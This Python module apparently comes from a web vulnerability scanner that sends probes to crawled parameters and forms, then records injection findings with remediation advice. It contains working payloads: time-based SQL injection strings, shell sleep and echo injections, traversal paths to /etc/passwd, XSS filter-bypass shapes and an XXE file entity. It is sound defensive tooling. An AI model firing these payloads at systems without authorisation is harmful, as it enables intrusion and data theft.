"""Input-handling probes on parameters the crawler found (profile: advanced, needs operator approval).

GET requests only, one harmless value per parameter, no data is written. Findings are 'likely' - they show
the application mishandles input and need a human to confirm exploitability:

* reflected input returned un-encoded  -> possible reflected XSS
* a stray quote makes the page print a database error -> possible SQL injection (error-based)
* a redirect parameter accepts an external address     -> open redirect (confirmed: the Location header is observed)
"""
from __future__ import annotations

import re
import secrets
import time
from urllib.parse import urlparse, urlunparse, parse_qsl, urlencode

from ..models import Finding, Verification as V
from ..scope import ScopeError
from . import crawler

CONF, LIKELY = V.CONFIRMED.value, V.LIKELY.value
REDIRECT_PARAM = re.compile(r"(?i)^(u|go|jump|out|back|ru|r_url|url|next|redirect|redirect_uri|redirect_url|return|returnurl|return_to|goto|dest|destination|continue|target|to|redir|callback|forward|link)$")
SQL_ERR = re.compile(r"(?i)(You have an error in your SQL syntax|SQLSTATE\[|ORA-\d{5}|Unclosed quotation mark|PG::\w+Error|pg_query\(\)|sqlite3?\.OperationalError|SQLite3::|SQLITE_ERROR|SequelizeDatabaseError|SQLITE_\w+:|sequelize/lib/dialects|dialects/(sqlite|mysql|postgres)/query|sqlalchemy\.exc\.|psycopg2\.errors|org\.hibernate\.exception|java\.sql\.SQL\w*Exception|"
                     r"unrecognized token|incomplete input|(database|sql|query) error.{0,120}(syntax|near|unterminated|unclosed)|near \"[^\"]{0,40}\": syntax error|syntax error at or near|mysqli?_(query|fetch)|Microsoft OLE DB|ODBC SQL Server Driver|Incorrect syntax near|quoted string not properly terminated)")
EXTERNAL = "https://aegis-redirect-test.invalid/x"       # .invalid can never resolve, so nothing external is ever contacted


def _with(url: str, name: str, value: str) -> str:
    p = urlparse(url)
    q = [(k, value if k == name else v) for k, v in parse_qsl(p.query, keep_blank_values=True)]
    if name not in [k for k, _ in q]:
        q.append((name, value))
    return urlunparse((p.scheme, p.netloc, p.path, "", urlencode(q), ""))


def targets(res, cap=40):
    """(url-with-query, param) pairs from crawled URLs and GET forms."""
    out, seen = [], set()
    for u in res.pages:
        p = urlparse(u)
        for k, _ in parse_qsl(p.query, keep_blank_values=True):
            key = (p.path, k)
            if key not in seen:
                seen.add(key)
                out.append((u, k))
    for u in sorted(getattr(res, "api_urls", ())):                # GET API calls the page's JavaScript made (e.g. /rest/products/search?q=)
        p = urlparse(u)
        for k, _ in parse_qsl(p.query, keep_blank_values=True):
            if p.path.startswith("/socket.io"):
                continue
            key = (p.path, k)
            if key not in seen:
                seen.add(key)
                out.append((u, k))
    for base, names in res.params.items():
        fd = getattr(res, "form_defaults", {}).get(base)
        full = base + "?" + urlencode(fd) if fd else base          # a GET form is sent whole (its button too): many pages only run their query when the button field is present
        for k in names:
            key = (urlparse(base).path, k)
            if key not in seen:
                seen.add(key)
                out.append((full, k))
    return [(u, k) for u, k in out if not crawler.SWITCH_NAME.match(k) and not crawler.SWITCH_LINK.search(u)][:cap]


FILE_PARAM = re.compile(r"(?i)(file|page|path|include|template|doc|document|folder|dir|load|read|view|inc|lang|module|name)")
URL_PARAM = re.compile(r"(?i)(^|_)(url|uri|link|src|source|target|dest|site|feed|image|img|fetch|callback|host|domain)($|_)")
PASSWD = re.compile(r"root:[x*!]?:0:0:")
WININI = re.compile(r"(?i)\[(fonts|extensions|mci extensions)\]")
TRAVERSALS = ["../../../../../../../../etc/passwd", "/etc/passwd", "....//....//....//....//....//....//....//....//etc/passwd", "..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
              "%252e%252e%252f" * 8 + "etc%252fpasswd", "../../../../../../../../windows/win.ini"]


# every delay stands in a subquery of its own, so the database runs it once and not once for every row of the table (that would block the site for minutes)
TIMED = [("sqli", "' AND (SELECT 1 FROM (SELECT SLEEP(3))a)-- ", "' AND (SELECT 1 FROM (SELECT SLEEP(0))a)-- ", "MySQL-style delay"), ("sqli", "'||pg_sleep(3)--", "'||pg_sleep(0)--", "PostgreSQL-style delay"),
         ("sqli", "' AND 9=(SELECT SUM(LIKE('A',UPPER(HEX(RANDOMBLOB(100000000+a))))) FROM (SELECT 1 a UNION SELECT 2 UNION SELECT 3 UNION SELECT 4 UNION SELECT 5))-- ", "' AND 9=(SELECT SUM(LIKE('A',UPPER(HEX(RANDOMBLOB(a))))) FROM (SELECT 1 a UNION SELECT 2 UNION SELECT 3 UNION SELECT 4 UNION SELECT 5))-- ", "SQLite-style heavy computation"),
         ("sqli", "' OR 9=(SELECT SUM(LIKE('A',UPPER(HEX(RANDOMBLOB(100000000+a))))) FROM (SELECT 1 a UNION SELECT 2 UNION SELECT 3 UNION SELECT 4 UNION SELECT 5))-- ", "' OR 9=(SELECT SUM(LIKE('A',UPPER(HEX(RANDOMBLOB(a))))) FROM (SELECT 1 a UNION SELECT 2 UNION SELECT 3 UNION SELECT 4 UNION SELECT 5))-- ", "SQLite-style heavy computation (OR form)"),
         ("cmdi", ";sleep 3", ";sleep 0", "shell 'sleep'"), ("codeinj", '__import__("time").sleep(3)', '__import__("time").sleep(0)', "a 3-second Python sleep")]


FIVE = "UNION SELECT 5)"
FIFTEEN = " ".join(f"UNION SELECT {n}" for n in range(5, 16)) + ")"


async def timed_probe(send, base_value="1"):
    """Blind detection by delay. send(value) performs one request. A kind counts only when: the delayed payload is >=2.2 s slower than the plain request, the same
    payload with a zero delay is not slow (so the server is not just slow or rate limiting), and the delay comes back when asked a second time. Returns (kind, label, seconds) or None. Sleeps are 3 s at most."""
    async def t(v):
        t0 = time.monotonic()
        await send(v)
        return time.monotonic() - t0
    tb = min(await t(base_value), await t(base_value))             # the quickest answer is the honest one: a busy machine only ever adds time
    for kind, bad, ctl, label in TIMED:
        pre = base_value if kind == "sqli" else ""
        for _ in range(2):                                         # a delay that was clearly there but failed the comparison is measured once more from the start: one busy moment must not hide it
            work = bad
            tp = await t(pre + work)
            if tp - tb < 0.7 or (FIVE not in work and tp - tb < 2.2):
                break
            if FIVE in work and tp - tb < 2.2:                     # SQLite cannot wait, it can only compute, and a fast server is done early: three times the work must take clearly longer
                first, work = min(tp, await t(pre + work)), work.replace(FIVE, FIFTEEN)
                tp = await t(pre + work)
                if tp - tb < 1.8 * (first - tb):
                    continue
            if tp - tb >= 2.2:
                tc = min(await t(pre + ctl), await t(pre + ctl))
                if tc - tb < 1.2 and (tp2 := await t(pre + work)) - tc >= 2.0:       # slow again when asked again, quick in between
                    return kind, label, min(tp, tp2)
    return None


class _Listener:
    """Loopback-only listener used to prove a server-side request (SSRF) against a target that runs on this same machine."""
    def __init__(self):
        import threading
        from http.server import BaseHTTPRequestHandler, HTTPServer
        self.hits: list[str] = []
        outer = self

        class H(BaseHTTPRequestHandler):
            def do_GET(self):
                outer.hits.append(self.path)
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"aegis")

            def log_message(self, *a):
                pass
        self.srv = HTTPServer(("0.0.0.0", 0), H)   # nosec B104 - needed so a target inside a container can call back; only used while testing a loopback target, answers a fixed word to a random token path
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    @staticmethod
    def addresses() -> list[str]:
        """Addresses a target may reach us on: itself (127.0.0.1), the primary LAN address, and the usual Docker bridge gateway (the target may run in a container)."""
        import socket
        out = ["127.0.0.1"]
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as so:
                so.connect(("192.0.2.1", 9))                  # no packet is sent; this only selects the outgoing interface
                mine = so.getsockname()[0]
                if re.match(r"10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.", mine):      # a site that refuses internal addresses may rightly open a public one: that would prove nothing
                    out.append(mine)
        except OSError:
            pass
        out.append("172.17.0.1")
        return list(dict.fromkeys(out))

    def close(self):
        self.srv.shutdown()
        self.srv.server_close()


def same_size(before, now) -> bool:
    """Two answers to the same question, for two identities: the greeting may differ, a different page is much longer or shorter."""
    return before is not None and abs(before - now) <= max(120, before * 0.06)


async def run(aud, client, res, label="anonymous", cap=40) -> list[Finding]:
    out: list[Finding] = []
    local = aud.host in ("127.0.0.1", "localhost", "::1")
    lst = _Listener() if local else None
    try:
        return await _run(aud, client, res, label, cap, out, lst)
    finally:
        if lst:
            lst.close()


async def _run(aud, client, res, label, cap, out, lst) -> list[Finding]:
    done = aud.__dict__.setdefault("_probed", {})                     # (path, name) -> size of the ordinary answer when it was tested
    for url, name in targets(res, cap):
        canary = "aegis" + secrets.token_hex(3)
        try:
            base = await aud.get(url, client=client)
            if base is None or same_size(done.get((urlparse(url).path, name)), len(base.text)):
                continue                      # already tested as another identity that got the same page. A 5xx baseline is kept: many endpoints answer 500 to a dummy value, and the probes compare against that text
            if base.status_code < 400 and not re.search(r"(?i)/(log-?in|sign-?in)", str(base.url)):
                done[(urlparse(url).path, name)] = len(base.text)
            base_txt = base.text[:300_000]
            probe = canary + '"\'<' + canary[-3:] + ">"
            r = await aud.get(_with(url, name, probe), client=client)
            if r is not None and "html" in r.headers.get("content-type", "") and probe in r.text[:600_000]:
                out.append(Finding(title=f"Input '{name}' is reflected without encoding (possible XSS)", category="injection", severity="medium", asset=aud.host, source="aegis-probe",
                                   url=url.split("?")[0], rule_id=f"probe:reflect:{urlparse(url).path}:{name}", confidence="medium", verification=LIKELY, cwe=["CWE-79"],
                                   evidence=f"Sent a harmless marker containing quote and angle-bracket characters in '{name}' ({label} session); the response contained it unchanged.",
                                   impact="If the reflected context allows script, an attacker can run JavaScript in a victim's browser (session theft, actions as the user).",
                                   remediation="Encode output for its context (HTML-escape), use a template engine with auto-escaping, add a strict CSP."))
            if not any(f.rule_id == f"probe:reflect:{urlparse(url).path}:{name}" for f in out):
                try:
                    pl = canary + "ok"
                    r0 = await aud.get(_with(url, name, pl), client=client)
                    if r0 is not None and "html" in r0.headers.get("content-type", "") and pl in r0.text[:600_000]:      # the value is echoed: try filter-bypass shapes (mixed case, other tags)
                        for var in (f"<ScRiPt>{canary}</sCrIpT>", f'"><svg onload={canary}>', f"'><img src=x onerror={canary}>", f"<iMg src=x oNerRor={canary}>"):
                            rv = await aud.get(_with(url, name, var), client=client)
                            if rv is not None and var in rv.text[:600_000]:
                                out.append(Finding(title=f"Input '{name}' is reflected with active HTML (possible XSS, filter bypass shape)", category="injection", severity="medium", asset=aud.host, source="aegis-probe",
                                                   url=url.split("?")[0], rule_id=f"probe:reflect:{urlparse(url).path}:{name}", confidence="medium", verification=LIKELY, cwe=["CWE-79"],
                                                   evidence=f"A harmless script/element shape ({var[:24]}...) sent in '{name}' ({label} session) came back unchanged. It only refers to AEGIS' own marker; nothing meaningful runs.",
                                                   impact="If the page does not encode it, an attacker can run JavaScript in a victim's browser.",
                                                   remediation="Encode output for its context instead of filtering tags; use auto-escaping templates and a strict CSP."))
                                break
                except ScopeError:
                    raise
                except Exception:
                    pass
            r = await aud.get(_with(url, name, "1'"), client=client)
            if r is not None:
                m = SQL_ERR.search(r.text[:300_000])
                if m and not SQL_ERR.search(base_txt):
                    out.append(Finding(title=f"Parameter '{name}' triggers a database error (possible SQL injection)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                       url=url.split("?")[0], rule_id=f"probe:sqli:{urlparse(url).path}:{name}", confidence="medium", verification=LIKELY, cwe=["CWE-89"],
                                       evidence=f"Appending a single quote to '{name}' made the page print a database error ({m.group(0)[:60]}). The unmodified request did not.",
                                       impact="An attacker may read or change the database.",
                                       remediation="Use parameterised queries / prepared statements for every database call; never build SQL by string concatenation. Hide database errors from users."))
            if not re.fullmatch(r"(?i)(submit|login|btn|button|token|user_token)", name):
                own = dict(parse_qsl(urlparse(url).query, keep_blank_values=True)).get(name, "")
                keep = [own.rsplit("/", 1)[0] + "/" + TRAVERSALS[0]] if "/" in own and "://" not in own else []          # the check may only look at how the value begins
                for val in (keep + TRAVERSALS if FILE_PARAM.search(name) else TRAVERSALS[:2]):
                    r = await aud.get(_with(url, name, val), client=client)
                    if r is not None and (PASSWD.search(r.text[:300_000]) or WININI.search(r.text[:300_000])) and not PASSWD.search(base_txt):
                        out.append(Finding(title=f"Parameter '{name}' reads files outside its folder (path traversal / file inclusion)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                           url=url.split("?")[0], rule_id=f"probe:traversal:{urlparse(url).path}:{name}", confidence="high", verification=CONF, cwe=["CWE-22"],
                                           evidence=f"Sending '{val}' in '{name}' made the page return the content of a system file (a harmless, world-readable one). Only the fact is stored, not the content.",
                                           impact="Attackers can read configuration files, source code and secrets on the server, and may reach code execution.",
                                           remediation="Never use a request value as a file name. Map allowed values to files with a fixed list, reject '..' and absolute paths, and run the app with minimal file permissions."))
                        break
            if not re.fullmatch(r"(?i)(submit|login|btn|button|action|token|user_token)", name):
                tag = "AEGIS" + secrets.token_hex(2)
                orig_v = dict(parse_qsl(urlparse(url).query, keep_blank_values=True)).get(name, "1")
                for sep in (";", "|", "&&"):
                    r = await aud.get(_with(url, name, f"{orig_v}{sep}echo {tag}$((6*7))"), client=client)
                    if r is not None and f"{tag}42" in r.text[:300_000]:
                        out.append(Finding(title=f"Parameter '{name}' runs operating-system commands (command injection)", category="injection", severity="critical", asset=aud.host, source="aegis-probe",
                                           url=url.split("?")[0], rule_id=f"probe:cmdi:{urlparse(url).path}:{name}", confidence="high", verification=CONF, cwe=["CWE-78"],
                                           evidence=f"Adding '{sep}echo <marker>$((6*7))' to '{name}' made the page print the marker followed by 42, which only a shell computes. Nothing else was run.",
                                           impact="An attacker can run any command on the server: full takeover.",
                                           remediation="Never pass request values to a shell. Use the language's library functions or an argument list without a shell, and validate the value against a strict allow-list."))
                        break
            if not re.fullmatch(r"(?i)(submit|login|btn|button|action|token|user_token)", name):
                m1, m2 = secrets.token_hex(2), secrets.token_hex(2)
                for syn, pre in (("{{3*13}}", "tpl"), ("${3*13}", "tpl"), ("<%= 3*13 %>", "tpl"), ("{{'7'*3}}", "rep")):
                    r = await aud.get(_with(url, name, f"{m1}{syn}{m2}"), client=client)
                    want = f"{m1}39{m2}" if pre == "tpl" else f"{m1}777{m2}"
                    if r is not None and want in r.text[:300_000]:
                        out.append(Finding(title=f"Parameter '{name}' is evaluated by a template engine (server-side template injection)", category="injection", severity="critical", asset=aud.host, source="aegis-probe",
                                           url=url.split("?")[0], rule_id=f"probe:ssti:{urlparse(url).path}:{name}", confidence="high", verification=CONF, cwe=["CWE-1336", "CWE-94"],
                                           evidence=f"Sending '{syn}' (arithmetic only) in '{name}' made the page print the computed result between two markers. Nothing else was run.",
                                           impact="Template injection normally leads to running any code on the server.",
                                           remediation="Never build a template from request text. Pass values to a fixed template as data, and use a sandboxed engine if users must write templates."))
                        break
                k1, k2 = 7, 191
                r0 = await aud.get(_with(url, name, "7"), client=client)
                r = await aud.get(_with(url, name, f"{k1}*{k2}"), client=client)
                if r is not None and str(k1 * k2) in r.text[:300_000] and not (r0 is not None and str(k1 * k2) in r0.text[:300_000]):
                    out.append(Finding(title=f"Parameter '{name}' is evaluated as code (code injection)", category="injection", severity="critical", asset=aud.host, source="aegis-probe",
                                       url=url.split("?")[0], rule_id=f"probe:codeinj:{urlparse(url).path}:{name}", confidence="medium", verification=LIKELY, cwe=["CWE-94"],
                                       evidence=f"Sending the arithmetic '{k1}*{k2}' in '{name}' returned {k1 * k2}, which means the server computed it. Nothing else was run.",
                                       impact="An attacker can usually run any code on the server.",
                                       remediation="Never evaluate request text (eval/exec/compile). Parse the value with a strict parser or a fixed list of operations."))
            if not any(f.rule_id.split(":")[-1] == name and f.rule_id.startswith(("probe:sqli", "probe:cmdi", "probe:codeinj", "probe:ssti")) and urlparse(url).path in f.rule_id for f in out):
                async def _sg(v, _u=url, _n=name):
                    return await aud.get(_with(_u, _n, v), client=client)
                hit = await timed_probe(_sg)
                if hit:
                    kind, label, secs = hit
                    cw = {"sqli": "CWE-89", "cmdi": "CWE-78", "codeinj": "CWE-94"}[kind]
                    nm = {"sqli": "SQL injection (blind, time-based)", "cmdi": "command injection (blind, time-based)", "codeinj": "code injection (blind, time-based)"}[kind]
                    out.append(Finding(title=f"Parameter '{name}': {nm}", category="injection", severity="critical" if kind != "sqli" else "high", asset=aud.host, source="aegis-probe",
                                       url=url.split("?")[0], rule_id=f"probe:{kind}:{urlparse(url).path}:{name}", confidence="medium", verification=LIKELY, cwe=[cw],
                                       evidence=f"{label} in '{name}' made the answer take {secs:.1f}s; the same request with a zero delay was fast. (Repeatable timing difference, no data read.)",
                                       impact="Attackers can read or change data (SQL) or run code (command/code injection) even though the page shows nothing back.",
                                       remediation="Use parameterised queries; never pass request values to a shell or an evaluator; validate against strict allow-lists."))
            if not re.fullmatch(r"(?i)(submit|login|btn|button|action|token|user_token)", name):
                for fv in ("{0}", "{config}", "{__class__}", "%(a)s"):
                    r = await aud.get(_with(url, name, fv), client=client)
                    txt = r.text[:300_000] if r is not None else ""
                    if r is not None and re.search(r"<[\w.]+ object at 0x[0-9a-f]+>|<class '", txt) and not re.search(r"<[\w.]+ object at 0x[0-9a-f]+>|<class '", base_txt):
                        out.append(Finding(title=f"Parameter '{name}' is used as a format string (string-format injection)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                           url=url.split("?")[0], rule_id=f"probe:ssti:fmt:{urlparse(url).path}:{name}", confidence="medium", verification=LIKELY, cwe=["CWE-1336", "CWE-134"],
                                           evidence=f"Sending '{fv}' in '{name}' made the page print an internal object description, which means the value was used as a format template. Nothing else was sent.",
                                           impact="Format strings can expose internal objects and secrets (configuration, keys) held by the application.",
                                           remediation="Never use request text as the format/template string; pass it as an argument to a fixed format."))
                        break
            if not re.fullmatch(r"(?i)(submit|login|btn|button|action|token|user_token)", name):
                ctag = "aegis" + secrets.token_hex(3)
                r = await aud.get(_with(url, name, f"x%0d%0aX-Aegis-Crlf: {ctag}").replace("%250d%250a", "%0d%0a"), client=client)
                if r is not None and r.headers.get("x-aegis-crlf") == ctag:
                    out.append(Finding(title=f"Parameter '{name}' can add response headers (CRLF injection / response splitting)", category="injection", severity="medium", asset=aud.host, source="aegis-probe",
                                       url=url.split("?")[0], rule_id=f"probe:crlf:{urlparse(url).path}:{name}", confidence="high", verification=CONF, cwe=["CWE-113"],
                                       evidence=f"A carriage-return/line-feed in '{name}' made the server send a new header named X-Aegis-Crlf carrying AEGIS' marker.",
                                       impact="Attackers can set cookies, redirect victims or poison caches through injected headers.",
                                       remediation="Reject or strip CR and LF from any value written into a header; use the framework's header API."))
            if lst and URL_PARAM.search(name):
                tok = "aegis-" + secrets.token_hex(4)
                for addr in lst.addresses():
                    su = _with(url, name, f"http://{addr}:{lst.port}/{tok}")
                    aud.g.check_url(su.split("?")[0])
                    await aud.g.throttle()
                    was = client.follow_redirects
                    client.follow_redirects = False                  # a redirect to our address is an open redirect, not SSRF: only the SERVER itself may reach the listener
                    try:
                        await client.get(su, follow_redirects=False)
                    except Exception:
                        pass
                    client.follow_redirects = was
                    if any(tok in h for h in lst.hits):
                        break
                if any(tok in h for h in lst.hits):
                    out.append(Finding(title=f"Parameter '{name}' makes the server fetch any address (SSRF)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                       url=url.split("?")[0], rule_id=f"ssrf:probe:{urlparse(url).path}:{name}", confidence="high", verification=CONF, cwe=["CWE-918"],
                                       evidence=f"AEGIS' own listener on this machine received a request caused by '{name}' (token matched).",
                                       impact="Attackers can make your server call internal services, cloud metadata addresses and other hosts that are hidden from the internet.",
                                       remediation="Fetch only addresses from a fixed allow-list, resolve the host first and refuse private/loopback/link-local ranges, disable redirects, and place the fetcher in a network zone without access to internal systems."))
            if REDIRECT_PARAM.match(name):
                client.follow_redirects = False
                aud.g.check_url(_with(url, name, EXTERNAL).split("?")[0])
                await aud.g.throttle()
                orig = dict(parse_qsl(urlparse(url).query)).get(name, "")
                tries = [(EXTERNAL, ""), ("//aegis-redirect-test.invalid/x", " (protocol-relative form: the check only rejects http:// and https://)")]
                if orig.startswith(("http://", "https://")):          # the app allow-lists some address: test the classic substring bypasses with that very address
                    tries += [(f"https://aegis-redirect-test.invalid/?{orig}", " (bypasses the allow-list: the check only looks for an approved address anywhere in the text)"),
                              (f"https://aegis-redirect-test.invalid/#{orig}", " (bypasses the allow-list via the fragment)")]
                rr, loc, how = None, "", ""
                for val, how in tries:
                    aud.g.check_url(_with(url, name, val).split("?")[0])
                    await aud.g.throttle()
                    rr = await client.get(_with(url, name, val), follow_redirects=False)
                    loc = rr.headers.get("location", "")
                    if rr.is_redirect and urlparse(loc).hostname == "aegis-redirect-test.invalid":
                        break
                if rr is not None and rr.is_redirect and urlparse(loc).hostname == "aegis-redirect-test.invalid":
                    out.append(Finding(title=f"Open redirect via parameter '{name}'", category="injection", severity="medium", asset=aud.host, source="aegis-probe",
                                       url=url.split("?")[0], rule_id=f"probe:redirect:{urlparse(url).path}:{name}", confidence="high", verification=CONF, cwe=["CWE-601"],
                                       evidence=f"{rr.status_code} Location: {loc}{how}", impact="Attackers can send victims a trusted-looking link that lands on a phishing site.",
                                       remediation="Only redirect to relative paths or to an allow-list of known hosts."))
        except ScopeError:
            continue
        except Exception:      # one broken URL must not stop the rest; absence of results is reported via the check's own status
            continue
    return out


async def run_forms(aud, client, res, label="anonymous", cap=14) -> tuple[list[Finding], int]:
    """POST forms: the same harmless markers (quote, echo arithmetic, reflection) sent in each text field.
    POST is a state-changing method, so this only runs when the operator approved write tests (disposable test data) - see AuthConfig.write_approved."""
    out: list[Finding] = []
    cfg = getattr(aud, "auth_cfg", None)
    if not (cfg and getattr(cfg, "write_approved", False)):
        return out, 0
    aud.g.require_profile("advanced")
    from urllib.parse import urljoin
    done = aud.__dict__.setdefault("_probed", {})
    n = 0
    seen = set()
    for f in res.forms:
        if f["method"] != "post" or any(x["type"] in ("password", "file") for x in f["inputs"]):
            continue
        key = f["action_url"].split("?")[0]
        fields = [x for x in f["inputs"] if x["type"] in ("text", "search", "textarea", "input", "") and x["name"]]
        if key in seen or not fields or n >= cap:
            continue
        seen.add(key)
        page = f.get("page") or key
        shown = await aud.get(page, client=client)
        if shown is not None and shown.status_code < 400:
            if same_size(done.get(("form", key)), len(shown.text)):
                continue                                              # another identity was shown the same form and it was tested then
            done[("form", key)] = len(shown.text)
        n += 1
        for fld in fields:
            try:
                async def send(value):
                    pg = await aud.get(page, client=client)           # fresh hidden fields (anti-forgery tokens) for every request
                    form = f
                    if pg is not None and "html" in pg.headers.get("content-type", ""):
                        for f2 in crawler.parse_html(pg.text[:600_000]).forms:
                            if f2["method"] == "post" and urljoin(page, f2["action"] or page).split("?")[0] == urljoin(page, f["action"] or page).split("?")[0]:
                                form = dict(f2, action_url=f["action_url"])
                                break
                    data = {}
                    for x in form["inputs"]:
                        if not x["name"] or x["type"] in ("checkbox", "radio", "file", "reset", "image"):
                            continue
                        if x["type"] in ("submit", "button"):
                            if x.get("value"):
                                data.setdefault(x["name"], x["value"])
                            continue
                        data[x["name"]] = x.get("value") or "1"
                    data[fld["name"]] = value
                    return await aud.get(f["action_url"], method="POST", client=client, data=data)
                tag = "AEGIS" + secrets.token_hex(2)
                for sep in (";", "|", "&&"):
                    r = await send(f"1{sep}echo {tag}$((6*7))")
                    if r is not None and f"{tag}42" in r.text[:300_000]:
                        out.append(Finding(title=f"Form field '{fld['name']}' runs operating-system commands (command injection)", category="injection", severity="critical", asset=aud.host, source="aegis-probe",
                                           url=key, rule_id=f"probe:cmdi:{urlparse(key).path}:{fld['name']}", confidence="high", verification=CONF, cwe=["CWE-78"],
                                           evidence=f"Sending '{sep}echo <marker>$((6*7))' in '{fld['name']}' (POST, {label} session) made the page print the marker followed by 42.",
                                           impact="An attacker can run any command on the server.", remediation="Never pass form values to a shell; use library functions or an argument list and a strict allow-list."))
                        break
                base_r = await send("1")
                r = await send("1'")
                if r is not None and SQL_ERR.search(r.text[:300_000]) and not (base_r is not None and SQL_ERR.search(base_r.text[:300_000])):
                    out.append(Finding(title=f"Form field '{fld['name']}' triggers a database error (possible SQL injection)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                       url=key, rule_id=f"probe:sqli:{urlparse(key).path}:{fld['name']}", confidence="medium", verification=LIKELY, cwe=["CWE-89"],
                                       evidence=f"A single quote in '{fld['name']}' (POST, {label} session) made the page print a database error.", impact="An attacker may read or change the database.",
                                       remediation="Use parameterised queries / prepared statements; hide database errors from users."))
                canary = "aegis" + secrets.token_hex(3)
                probe = canary + '"\'<' + canary[-3:] + ">"
                r = await send(probe)
                if r is not None and "html" in r.headers.get("content-type", "") and probe in r.text[:600_000]:
                    out.append(Finding(title=f"Form field '{fld['name']}' is reflected without encoding (possible XSS)", category="injection", severity="medium", asset=aud.host, source="aegis-probe",
                                       url=key, rule_id=f"probe:reflect:{urlparse(key).path}:{fld['name']}", confidence="medium", verification=LIKELY, cwe=["CWE-79"],
                                       evidence=f"A marker with quote and angle-bracket characters sent in '{fld['name']}' (POST, {label} session) came back unchanged.",
                                       impact="If the context allows script, an attacker can run JavaScript in a victim's browser.", remediation="HTML-encode output for its context; use auto-escaping templates; add a strict CSP."))
                try:
                    m1, m2 = secrets.token_hex(2), secrets.token_hex(2)
                    for syn in ("{{3*13}}", "${3*13}", "<%= 3*13 %>"):
                        rs = await send(f"{m1}{syn}{m2}")
                        if rs is not None and f"{m1}39{m2}" in rs.text[:300_000]:
                            out.append(Finding(title=f"Form field '{fld['name']}' is evaluated by a template engine (server-side template injection)", category="injection", severity="critical", asset=aud.host, source="aegis-probe",
                                               url=key, rule_id=f"probe:ssti:{urlparse(key).path}:{fld['name']}", confidence="high", verification=CONF, cwe=["CWE-1336", "CWE-94"],
                                               evidence=f"Sending '{syn}' (arithmetic only) in '{fld['name']}' (POST, {label} session) made the page print the computed result between two markers.",
                                               impact="Template injection normally leads to running any code on the server.", remediation="Never build a template from request text; pass values as data to a fixed template."))
                            break
                except ScopeError:
                    raise
                except Exception:
                    pass
                try:
                    if re.search(r"(?i)xml|rss|feed|import|payload|document|opml|soap|svg", fld["name"]):
                        tg = "AEGIS" + secrets.token_hex(3)
                        rx = await send(f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "{tg}">]><r><a>&x;</a><title>&x;</title><name>&x;</name><item><title>&x;</title></item></r>')
                        if rx is not None and tg in rx.text[:300_000] and "&x;" not in rx.text[:300_000]:
                            ev = f"XML placed in the form field '{fld['name']}' (POST, {label} session) was parsed and its harmless internal entity expanded in the answer."
                            conf, ver = "medium", LIKELY
                            rf = await send('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY y SYSTEM "file:///etc/passwd">]><r><a>&y;</a><title>&y;</title><name>&y;</name><item><title>&y;</title></item></r>')
                            if rf is not None and PASSWD.search(rf.text[:300_000]):
                                ev += " A second request with an external file entity returned a world-readable system file (only the fact is stored)."
                                conf, ver = "high", CONF
                            out.append(Finding(title=f"XML in form field '{fld['name']}' is parsed with entity expansion (XXE)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                               url=key, rule_id=f"probe:xxe:{urlparse(key).path}:{fld['name']}", confidence=conf, verification=ver, cwe=["CWE-611"], evidence=ev,
                                               impact="Attackers can make the server read local files, call internal addresses or exhaust memory.",
                                               remediation="Disable DTDs and external entities in the XML parser (defusedxml / FEATURE_SECURE_PROCESSING)."))
                except ScopeError:
                    raise
                except Exception:
                    pass
                try:
                    pg2 = await aud.get(page, client=client)         # stored input: the marker sent above should now show up when the page (or the list page) is loaded again
                    if r is not None and pg2 is not None and "html" in pg2.headers.get("content-type", "") and probe in pg2.text[:600_000] and not any(f.rule_id == f"probe:reflect:{urlparse(key).path}:{fld['name']}" for f in out):
                        out.append(Finding(title=f"Form field '{fld['name']}' is stored and shown again without encoding (stored XSS)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                           url=key, rule_id=f"probe:stored:{urlparse(key).path}:{fld['name']}", confidence="medium", verification=LIKELY, cwe=["CWE-79"],
                                           evidence=f"A marker with quote and angle-bracket characters sent in '{fld['name']}' (POST, {label} session) was returned unchanged when the page was loaded again.",
                                           impact="Every visitor who opens that page (including administrators) runs the attacker's script.", remediation="HTML-encode output for its context; auto-escaping templates; a strict CSP."))
                except ScopeError:
                    raise
                except Exception:
                    pass
                if not any(f.rule_id.startswith(("probe:sqli", "probe:cmdi")) and f.rule_id.endswith(":" + fld["name"]) for f in out):
                    async def _sf(v):
                        return await send(v)
                    hit = await timed_probe(_sf)
                    if hit:
                        kind, lab2, secs = hit
                        out.append(Finding(title=f"Form field '{fld['name']}': {kind.replace('sqli','SQL injection').replace('cmdi','command injection').replace('codeinj','code injection')} (blind, time-based)", category="injection", severity="high" if kind == "sqli" else "critical", asset=aud.host, source="aegis-probe",
                                           url=key, rule_id=f"probe:{kind}:{urlparse(key).path}:{fld['name']}", confidence="medium", verification=LIKELY, cwe=[{"sqli": "CWE-89", "cmdi": "CWE-78", "codeinj": "CWE-94"}[kind]],
                                           evidence=f"{lab2} in '{fld['name']}' (POST, {label} session) made the answer take {secs:.1f}s; with a zero delay it was fast.",
                                           impact="Data can be read or changed, or code run, even though the page shows nothing back.", remediation="Parameterised queries; never pass values to a shell or evaluator; strict allow-lists."))
                if URL_PARAM.search(fld["name"]) and aud.host in ("127.0.0.1", "localhost", "::1"):
                    lst2 = _Listener()
                    try:
                        tok = "aegis-" + secrets.token_hex(4)
                        for addr in lst2.addresses():
                            await send(f"http://{addr}:{lst2.port}/{tok}")
                            if any(tok in h for h in lst2.hits):
                                break
                        if any(tok in h for h in lst2.hits):
                            out.append(Finding(title=f"Form field '{fld['name']}' makes the server fetch any address (SSRF)", category="injection", severity="high", asset=aud.host, source="aegis-probe",
                                               url=key, rule_id=f"ssrf:probe:{urlparse(key).path}:{fld['name']}", confidence="high", verification=CONF, cwe=["CWE-918"],
                                               evidence=f"AEGIS' own listener received a request caused by '{fld['name']}' (POST, {label} session; token matched).",
